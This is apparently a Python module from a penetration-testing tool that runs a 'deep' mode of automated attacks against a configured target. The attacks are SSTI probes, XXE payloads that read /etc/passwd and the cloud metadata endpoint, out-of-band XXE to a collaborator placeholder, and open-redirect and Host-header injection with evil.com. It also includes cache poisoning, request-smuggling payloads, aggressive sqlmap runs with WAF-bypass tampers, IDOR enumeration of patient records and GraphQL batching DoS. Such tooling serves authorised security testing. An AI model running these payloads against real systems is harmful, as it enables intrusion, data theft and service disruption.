"""
nspect - modes/deep.py
Deep Pentest Mode — All FDA tasks + extended testing:
SSTI, XXE, Open Redirect, Cache Poisoning, Subdomain Takeover,
Host Header Injection, HTTP Request Smuggling hints, Advanced SQLi
"""

import os
import re
from core.utils import (info, ok, warn, err, run, curl, save, check_tool, task_hdr, ts)
from core.config import CFG, mark, task_dir


def run_deep_pentest():
    """Run all FDA tasks then extended deep tests"""
    task_hdr("DEEP", "Deep Penetration Testing Mode", "CRITICAL")
    d = task_dir("deep")

    # First run all FDA scope tasks
    from tasks.recon import RECON_TASKS
    from tasks.web import WEB_TASKS
    from tasks.data import DATA_TASKS
    from tasks.infra import INFRA_TASKS
    from tasks.devsec import DEVSEC_TASKS

    all_fda = {}
    all_fda.update(RECON_TASKS)
    all_fda.update(WEB_TASKS)
    all_fda.update(DATA_TASKS)
    all_fda.update(INFRA_TASKS)
    all_fda.update(DEVSEC_TASKS)

    total = len(all_fda)
    for i, (tid, fn) in enumerate(all_fda.items(), 1):
        info(f"[{i}/{total}] Running FDA task {tid}…")
        try:
            fn()
        except Exception as e:
            err(f"Task {tid} failed: {e}")
            mark(tid, "ERROR", str(e))

    # Extended deep tests
    info("Starting extended deep pentest tests…")
    _test_ssti(d)
    _test_xxe(d)
    _test_open_redirect(d)
    _test_cache_poison(d)
    _test_subdomain_takeover(d)
    _test_host_header(d)
    _test_http_smuggling(d)
    _test_advanced_sqli(d)
    _test_broken_object_level(d)
    _test_graphql_deep(d)

    ok("Deep pentest mode complete!")


def _test_ssti(d):
    """Server-Side Template Injection"""
    sub_d = os.path.join(d, "ssti")
    os.makedirs(sub_d, exist_ok=True)
    url = CFG.target_url
    findings = []

    ssti_payloads = [
        ("{{7*7}}", "49"),               # Jinja2, Twig
        ("${7*7}", "49"),                 # EL, Freemarker
        ("<%= 7*7 %>", "49"),            # ERB (Ruby)
        ("#{7*7}", "49"),                 # Ruby interpolation
        ("{{7*'7'}}", "7777777"),        # Jinja2 specific
        ("${{7*7}}", "49"),              # Freemarker
        ("{7*7}", "49"),                 # Smarty
        ("*{7*7}", "49"),               # Spring Expression
    ]

    for ep in ["/search", "/api/search", "/render", "/template", "/preview", "/api/message"]:
        for payload, expected in ssti_payloads:
            out, _ = curl(f"{url}{ep}?q={payload}", timeout=10, silent=True)
            if expected in out:
                findings.append(f"SSTI at {ep} with payload: {payload} → {expected}")
                save(out, f"{sub_d}/ssti_{ep.replace('/','_')}.txt")
                warn(f"SSTI FOUND: {ep} | {payload}")
                break

    mark("deep_ssti", "FAIL" if findings else "PASS",
         "; ".join(findings) if findings else "No SSTI detected",
         severity="CRITICAL" if findings else "INFO", cvss=9.8 if findings else 0.0)


def _test_xxe(d):
    """XML External Entity Injection"""
    sub_d = os.path.join(d, "xxe")
    os.makedirs(sub_d, exist_ok=True)
    url = CFG.target_url
    findings = []

    xxe_payloads = [
        # Classic XXE
        """<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>""",
        # SSRF via XXE
        f"""<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&xxe;</root>""",
        # Blind XXE with OOB
        """<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://BURP_COLLABORATOR/"> %xxe;]><root/>""",
    ]

    xml_endpoints = ["/api/upload", "/api/import", "/api/parse", "/api/convert",
                     "/api/report", "/api/export"]

    for ep in xml_endpoints:
        for payload in xxe_payloads[:2]:  # test first 2
            out, _ = curl(f"{url}{ep}", extra_args=[
                "-X", "POST", "-H", "Content-Type: application/xml", "-d", payload
            ], timeout=10, silent=True)
            if "root:" in out or "169.254" in out or "ami-id" in out:
                findings.append(f"XXE at {ep}!")
                save(out, f"{sub_d}/xxe_{ep.replace('/','_')}.txt")
                warn(f"XXE FOUND: {ep}")

    save("""# XXE Manual Testing Payloads
# 1. Classic file read:
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>

# 2. SSRF via XXE → IMDS:
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<root>&xxe;</root>

# 3. Blind XXE (use Burp Collaborator):
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://YOUR_BURP_COLLABORATOR/xxe">
%xxe;]><root/>

# Test in: SOAP endpoints, XML file upload, SVG upload,
# docx/xlsx import, RSS readers, any XML-consuming endpoint
""", f"{sub_d}/xxe_guide.txt")

    mark("deep_xxe", "FAIL" if findings else "PASS",
         "; ".join(findings) if findings else "No XXE detected",
         severity="CRITICAL" if findings else "INFO", cvss=9.1 if findings else 0.0)


def _test_open_redirect(d):
    """Open Redirect Testing"""
    sub_d = os.path.join(d, "open_redirect")
    os.makedirs(sub_d, exist_ok=True)
    url = CFG.target_url
    findings = []

    redirect_params = ["redirect", "url", "next", "return", "returnUrl",
                        "redirect_uri", "continue", "goto", "destination", "rurl"]
    evil_url = "https://evil.com"

    for param in redirect_params:
        out, _ = curl(f"{url}?{param}={evil_url}", extra_args=["-I", "-L", "--max-redirs", "3"],
                      timeout=10, silent=True)
        if "location: https://evil.com" in out.lower():
            findings.append(f"Open redirect via param: {param}")
            save(out, f"{sub_d}/redirect_{param}.txt")
            warn(f"OPEN REDIRECT: ?{param}=https://evil.com")

        # URL encoding bypass
        encoded = "https:%2F%2Fevil.com"
        out2, _ = curl(f"{url}?{param}={encoded}", extra_args=["-I", "--max-redirs", "3"],
                       timeout=10, silent=True)
        if "location: https://evil.com" in out2.lower():
            findings.append(f"Open redirect (encoded) via param: {param}")

    mark("deep_redirect", "FAIL" if findings else "PASS",
         "; ".join(findings) if findings else "No open redirects detected",
         severity="MEDIUM" if findings else "INFO", cvss=6.1 if findings else 0.0)


def _test_cache_poison(d):
    """Web Cache Poisoning Tests"""
    sub_d = os.path.join(d, "cache_poison")
    os.makedirs(sub_d, exist_ok=True)
    url = CFG.target_url
    findings = []

    # Test unkeyed headers
    poison_headers = [
        ("X-Forwarded-Host", "evil.com"),
        ("X-Host", "evil.com"),
        ("X-Forwarded-Scheme", "http"),
        ("X-Original-URL", "/admin"),
        ("X-Rewrite-URL", "/admin"),
    ]

    for header, value in poison_headers:
        out, _ = curl(url, extra_args=["-H", f"{header}: {value}"], timeout=10, silent=True)
        if "evil.com" in out:
            findings.append(f"Cache poison: {header}: {value} reflected in response!")
            save(out, f"{sub_d}/cache_{header.replace('-','_')}.txt")
            warn(f"CACHE POISON: {header}")

    save("""# Cache Poisoning — Burp Suite Testing (param miner extension)
# 1. Install Burp Extension: Param Miner
# 2. Right-click request → Extensions → Param Miner → Guess headers
# 3. Look for reflected unkeyed headers in response
# 4. Key headers: X-Forwarded-Host, X-Host, X-Original-URL
#
# CloudFront-specific:
# Try: X-Forwarded-For, X-Forwarded-Proto in request
# Check if CF caches responses with these headers differently
""", f"{sub_d}/cache_guide.txt")

    mark("deep_cache", "FAIL" if findings else "PASS",
         "; ".join(findings) if findings else "No cache poisoning detected",
         severity="HIGH" if findings else "INFO", cvss=8.2 if findings else 0.0)


def _test_subdomain_takeover(d):
    """Subdomain Takeover Testing"""
    sub_d = os.path.join(d, "subdomain_takeover")
    os.makedirs(sub_d, exist_ok=True)
    t = CFG.target_host
    findings = []

    # Takeover fingerprints
    takeover_sigs = {
        "NoSuchBucket": "S3 Bucket",
        "There is no app configured": "Heroku",
        "No such app": "Heroku",
        "is not a registered InHeroku domain": "Heroku",
        "GitHub Pages": "GitHub Pages",
        "Fastly error: unknown domain": "Fastly",
        "The feed has not been shared for public": "Tumblr",
        "404 Not Found": "General 404",
    }

    # Get all subdomains
    subs = list(set(CFG.subdomains))
    if not subs:
        info("No subdomains discovered yet — running quick subdomain enum…")
        common_subs = ["www", "api", "admin", "staging", "dev", "test", "app",
                        "mail", "vpn", "cdn", "assets", "static", "beta", "old"]
        for sub in common_subs:
            out, rc = run(["dig", f"{sub}.{t}", "+short"], timeout=5, silent=True)
            if out.strip() and rc == 0:
                subs.append(f"{sub}.{t}")
        CFG.subdomains.extend(subs)

    info(f"Testing {len(subs)} subdomains for takeover…")
    for sub in subs:
        # Check for CNAME pointing to unclaimed service
        cname, _ = run(["dig", "CNAME", sub, "+short"], timeout=5, silent=True)
        if cname.strip():
            out, _ = curl(f"https://{sub}", timeout=8, silent=True)
            for sig, service in takeover_sigs.items():
                if sig in out:
                    findings.append(f"Subdomain takeover: {sub} → {service} (CNAME: {cname.strip()})")
                    save(f"Subdomain: {sub}\nCNAME: {cname}\nResponse: {out[:500]}",
                         f"{sub_d}/takeover_{sub.replace('.','_')}.txt")
                    warn(f"SUBDOMAIN TAKEOVER: {sub} → {service}")
                    break

    mark("deep_takeover", "FAIL" if findings else "PASS",
         "; ".join(findings) if findings else "No subdomain takeovers detected",
         severity="HIGH" if findings else "INFO", cvss=8.2 if findings else 0.0)


def _test_host_header(d):
    """Host Header Injection"""
    sub_d = os.path.join(d, "host_header")
    os.makedirs(sub_d, exist_ok=True)
    url = CFG.target_url
    findings = []

    test_hosts = ["evil.com", f"{CFG.target_host}.evil.com", "localhost", "127.0.0.1"]
    for test_host in test_hosts:
        out, _ = curl(url, extra_args=["-H", f"Host: {test_host}"], timeout=10, silent=True)
        if test_host in out:
            findings.append(f"Host header injection: Host: {test_host} reflected!")
            save(out[:2000], f"{sub_d}/host_{test_host.replace('.','_')}.txt")
            warn(f"HOST HEADER INJECTION: {test_host}")
        # Password reset poisoning potential
        if "reset" in out.lower() or "forgot" in out.lower():
            findings.append(f"Password reset with poisoned Host header may be exploitable")

    mark("deep_host", "FAIL" if findings else "PASS",
         "; ".join(findings) if findings else "No host header injection",
         severity="HIGH" if findings else "INFO", cvss=6.5 if findings else 0.0)


def _test_http_smuggling(d):
    """HTTP Request Smuggling (guidance)"""
    sub_d = os.path.join(d, "smuggling")
    os.makedirs(sub_d, exist_ok=True)
    save("""# HTTP Request Smuggling Testing Guide
# Requires Burp Suite Pro + HTTP Request Smuggler extension

SETUP:
1. Install Burp extension: HTTP Request Smuggler
2. Right-click any request → Extensions → HTTP Request Smuggler → Smuggle probe

TEST PAYLOADS:
CL.TE (Content-Length takes priority, Transfer-Encoding ignored by backend):
POST / HTTP/1.1
Host: TARGET
Content-Length: 6
Transfer-Encoding: chunked

0

X

TE.CL (Transfer-Encoding takes priority):
POST / HTTP/1.1
Host: TARGET
Content-Length: 3
Transfer-Encoding: chunked

1
X
0

WHY IT MATTERS FOR AWS/ALB:
- AWS ALB + EC2 combinations are often vulnerable
- ALB may process differently from nginx/apache on EC2
- Impact: access other users' requests, bypass access controls

DETECTION SIGNS:
- Timeout on crafted request
- 400 response with timing difference
- Burp Smuggler reports CL.TE or TE.CL vulnerability
""", f"{sub_d}/smuggling_guide.txt")
    info("HTTP smuggling guide saved — requires Burp Suite Pro for testing")
    mark("deep_smuggling", "PARTIAL", "Requires Burp Suite Pro", severity="HIGH", cvss=8.1)


def _test_advanced_sqli(d):
    """Advanced SQLi — time-based blind, WAF bypass"""
    sub_d = os.path.join(d, "advanced_sqli")
    os.makedirs(sub_d, exist_ok=True)
    url = CFG.target_url
    findings = []

    if not check_tool("sqlmap"):
        warn("sqlmap not installed"); return

    auth_args = []
    if CFG.jwt:
        auth_args = ["--headers", f"Authorization: Bearer {CFG.jwt}"]

    # Time-based blind SQLi with WAF bypass tamper scripts
    test_urls = [f"{url}/api/search?q=test", f"{url}/api/user?id=1"]
    for test_url in test_urls:
        out, _ = run(["sqlmap", "-u", test_url, "--batch", "--level=5", "--risk=3",
                       "--tamper=space2comment,between,charunicodeencode,randomcase",
                       "--technique=T,B,U", "--dbms=mysql,postgresql",
                       "--output-dir", sub_d] + auth_args, timeout=300)
        if "injectable" in out.lower():
            findings.append(f"Advanced SQLi (blind/WAF bypass): {test_url}")
            warn(f"BLIND SQLI: {test_url}")

    mark("deep_sqli", "FAIL" if findings else "PASS",
         "; ".join(findings) if findings else "No advanced SQLi detected",
         severity="CRITICAL" if findings else "INFO", cvss=9.8 if findings else 0.0)


def _test_broken_object_level(d):
    """BOLA/IDOR comprehensive test"""
    sub_d = os.path.join(d, "bola")
    os.makedirs(sub_d, exist_ok=True)
    url = CFG.target_url
    findings = []

    headers = []
    if CFG.jwt:
        headers = ["-H", f"Authorization: Bearer {CFG.jwt}"]

    # Test numeric ID patterns
    for ep in ["/api/user", "/api/patient", "/api/record", "/api/report",
                "/api/image", "/api/order", "/api/invoice"]:
        responses = {}
        for id_val in range(1, 6):
            out, _ = curl(f"{url}{ep}/{id_val}", extra_args=headers, timeout=8, silent=True)
            if out and len(out) > 30 and "not found" not in out.lower():
                responses[id_val] = len(out)
        if len(responses) > 1:
            findings.append(f"BOLA potential: {ep} returns data for IDs {list(responses.keys())}")
            ok(f"BOLA candidate: {ep}")

    # UUID/GUID patterns
    import uuid
    test_uuid = str(uuid.uuid4())
    for ep in ["/api/user", "/api/patient", "/api/record"]:
        out, _ = curl(f"{url}{ep}/{test_uuid}", extra_args=headers, timeout=8, silent=True)
        if out and "not found" not in out.lower() and len(out) > 20:
            findings.append(f"BOLA UUID endpoint: {ep}/{test_uuid}")

    save("\n".join(findings) if findings else "Manual BOLA testing required in Burp",
         f"{sub_d}/bola_results.txt")
    mark("deep_bola", "FAIL" if findings else "PARTIAL",
         "; ".join(findings) if findings else "BOLA requires authenticated multi-user testing",
         severity="CRITICAL", cvss=8.8)


def _test_graphql_deep(d):
    """GraphQL Deep Testing"""
    sub_d = os.path.join(d, "graphql")
    os.makedirs(sub_d, exist_ok=True)
    url = CFG.target_url
    findings = []

    graphql_endpoints = ["/graphql", "/api/graphql", "/v1/graphql", "/query"]
    headers = ["-H", "Content-Type: application/json"]
    if CFG.jwt:
        headers += ["-H", f"Authorization: Bearer {CFG.jwt}"]

    for ep in graphql_endpoints:
        # Introspection
        intr, _ = curl(f"{url}{ep}", extra_args=headers + ["-X", "POST",
                        "-d", '{"query":"{__schema{types{name}}}"}'], timeout=10, silent=True)
        if "types" in intr:
            findings.append(f"GraphQL introspection enabled: {ep}")
            save(intr, f"{sub_d}/introspection.json")
            ok(f"GraphQL at {ep}")

            # Try to dump all types
            dump, _ = curl(f"{url}{ep}", extra_args=headers + ["-X", "POST", "-d",
                '{"query":"{ __schema { queryType { fields { name description args { name type { name kind ofType { name kind } } } } } } }"}'],
                            timeout=10, silent=True)
            save(dump, f"{sub_d}/schema_dump.json")

        # Batching attack (DoS)
        batch_payload = json_batch = '[' + ','.join([
            '{"query":"query Q1 { __typename }"}' for _ in range(20)
        ]) + ']'
        batch_out, _ = curl(f"{url}{ep}", extra_args=headers + ["-X", "POST",
                              "-d", batch_payload], timeout=15, silent=True)
        if "[" in batch_out:
            findings.append(f"GraphQL batching allowed: {ep} — DoS risk")

    save("""# GraphQL Deep Testing Guide
# 1. Introspection → full schema dump → find hidden mutations
# 2. Mass assignment: add user with admin role via mutation
# 3. Query depth attack:
#    { user { friends { friends { friends { name } } } } }  (unlimited nesting)
# 4. Directive injection: @include(if: true)
# 5. Type confusion: pass string where int expected
# 6. Tool: InQL Burp extension for automated GraphQL testing
""", f"{sub_d}/graphql_guide.txt")

    mark("deep_graphql", "FAIL" if findings else "PASS",
         "; ".join(findings) if findings else "No GraphQL exposed",
         severity="HIGH" if findings else "INFO", cvss=7.5 if findings else 0.0)
